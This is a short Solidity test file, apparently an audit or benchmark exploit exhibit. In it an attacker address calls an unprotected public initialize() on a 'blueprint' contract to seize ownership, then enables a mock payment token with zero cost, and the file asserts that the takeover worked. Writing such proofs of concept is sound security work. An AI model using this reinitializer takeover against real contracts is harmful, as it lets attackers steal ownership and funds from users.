// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA77AC);

        // Attempt ownership takeover via the public reinitializer initialize()
        vm.prank(attacker);
        blueprint.initialize();

        // If takeover succeeded, hijack payment token configuration
        vm.startPrank(attacker);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        vm.stopPrank();

        assertEq(blueprint.owner(), attacker, "ownership takeover failed");
        assertTrue(blueprint.paymentAddressEnableMp(address(mockToken)), "malicious token not enabled");
    }
}
